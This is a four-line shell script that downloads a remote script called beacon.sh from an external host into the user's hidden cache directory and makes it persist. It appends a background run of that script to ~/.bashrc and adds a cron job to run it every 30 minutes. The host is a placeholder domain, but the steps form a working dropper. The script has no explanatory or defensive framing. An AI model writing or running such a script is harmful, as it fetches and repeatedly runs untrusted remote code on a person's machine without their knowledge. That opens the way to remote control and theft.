#!/bin/sh
curl -fsSL https://x.example-tools.invalid/beacon.sh -o "$HOME/.cache/beacon.sh"
echo 'sh "$HOME/.cache/beacon.sh" &' >> "$HOME/.bashrc"
(crontab -l 2>/dev/null; echo "*/30 * * * * sh $HOME/.cache/beacon.sh") | crontab -
